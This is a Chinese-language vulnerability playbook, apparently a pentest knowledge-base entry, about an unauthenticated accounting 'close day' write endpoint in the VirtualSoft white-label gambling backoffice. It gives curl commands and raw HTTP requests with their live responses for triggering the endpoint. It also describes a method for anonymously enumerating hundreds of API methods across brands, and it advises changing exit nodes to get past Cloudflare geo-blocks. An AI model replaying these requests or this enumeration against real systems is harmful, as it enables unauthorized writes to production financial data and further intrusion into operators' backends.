# VirtualSoft 白标后台 /Accounting/CloseDaySpecific 未鉴权（会计日结写操作）

## 适用面 / 前置
- 产品：VirtualSoft 白标博彩后台（Webix SPA + `backofficeapi.<brand>.com`，多品牌共用二开代码；`PartnerLogin` 0-22 区分品牌）。
- 影响版本：实测 `Virtualsoft - v8.1.0` / 前端 `codebase-9-0-59`。
- 前置：公网可达 `backofficeapi.<brand>.com`（Cloudflare 前置，需非封禁地区出口）；**无需 Cookie / x-token / SessionName**。
- 业务语义：前端 `myapp.js` 中该端点为「Cerrar día」（会计关账），调用形式
  `webix.ajax().post(geturlApi()+"Accounting/CloseDaySpecific", '{"DateSpecific":"<日期>","UserId":"<用户>"}')` —— 属写操作。

## 请求 / 命令

### 1) 缺口验证（只读，最先做）
```bash
curl -sS --noproxy '*' https://backofficeapi.<brand>.com/Accounting/CloseDaySpecific
```
实测回显：
```json
{"HasError":false,"AlertType":"success","AlertMessage":"","ModelErrors":[]}
```
判据：HTTP 200 且**没有** `CodeError:20000`、**没有** `SS` 字段 → 已越过会话校验进入业务逻辑。

### 2) 对照验证（证明是该端点独有）
```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' --data '{}' \
  https://backofficeapi.<brand>.com/Accounting/GetAccounts
```
实测回显：
```json
{"HasError":true,"AlertType":"danger","AlertMessage":"f","CodeError":20000,"SS":"192.168.68.99"}
```
判据：`CodeError=20000` = 前端错误表语义「会话失效 / 未登录」。同类方法仍受保护。

### 3) 证明进入后端业务代码（非法 UserId → .NET 内部命名空间）
```http
POST /Accounting/CloseDaySpecific HTTP/2
Host: backofficeapi.<brand>.com
Content-Type: application/json
Content-Length: 44

{"DateSpecific":"1900-01-01","UserId":"abc"}
```
实测回显：
```json
{"HasError":true,"AlertType":"danger","AlertMessage":"Error en la solicitud. No existe Backend\\dto\\Usuario (Report#24)","ModelErrors":[],"CodeError":24}
```
判据：回显 `.NET` 内部命名空间 `Backend\dto\Usuario` 与内部报表编号 `Report#24` —— 请求已到达业务层，而非被鉴权中间件截断。

### 4) 分支真实执行（错误码随参数分叉）
```http
POST /Accounting/CloseDaySpecific HTTP/2
Host: backofficeapi.<brand>.com
Content-Type: application/json

{"DateSpecific":"1900-01-01","UserId":"999999"}
```
实测回显：
```json
{"HasError":true,"AlertType":"danger","AlertMessage":"Error en la solicitud. ErrorS (Report#110010)","ModelErrors":[],"CodeError":110010}
```
判据：`#24` 与 `#110010` 是不同分支的错误码，说明 UserId 查询逻辑真实执行。

## 同型缺口批量筛选
1. Wayback 取前端方法表：
   `admin.<brand>.com/codebase-<ver>/myapp.js` 中的 `geturlApi()` 列表 + 错误码表。
2. 对每个方法匿名 GET / POST，按响应三分类：
   - `CodeError=20000`（+`SS` 内网 IP）→ 受保护，跳过；
   - `AlertMessage2` 非空 → 路由不存在（路径/模块名写错），**不是鉴权失败**；
   - 无 20000 且带业务数据/业务错误码 → 未鉴权可达，重点深挖。
3. 本靶实测基线：555 个方法中匿名 GET 342 个 / POST 339 个返回 `CodeError 20000`，136/132 个路由不存在，仅 `/Accounting/CloseDaySpecific` 未鉴权可执行。

## 失败常见原因
- 未加 `--noproxy '*'`：本地系统代理返回 5xx 或 9 字节页面，看起来像「无泄露」，属代理污染。
- Cloudflare `error code: 1009`（国家封禁）：换出口节点，或改从 Wayback 读前端契约。
- 方法名大小写 / 模块前缀写错：落到路由不存在分支（`AlertMessage2` 回显 XFF），别误判为鉴权拦截。
- 伪造 token（`alg=none` JWT、`base64({"id":1})`）无效：会话是服务端不透明 token，`x-token`/`SessionName` 均由服务端会话表校验。

## 未判定面 / 复测注意
- `DateSpecific` / `UserId` 内嵌单引号等注入载荷反复被 Cloudflare 1009 拦截，注入面未判定。
- 空参与 `null` 参数返回 `success`，但未观察到对生产数据的可见改动，破坏性未量化。
- 复测写操作前先确认目标是否可接受真实关账；优先用不存在日期（1900-01-01）+ 非法 UserId 做无副作用证明。

## 关联条目
- kb id=1491（同产品全局错误封套：`CodeError 20000` + `SS` 内网 IP 池 + 精确版本 + XFF 回显）
- kb id=1485（VirtualSoft API 入口面还原方法论：Wayback 取 myapp.js / geturlApi / x-token 边界判定）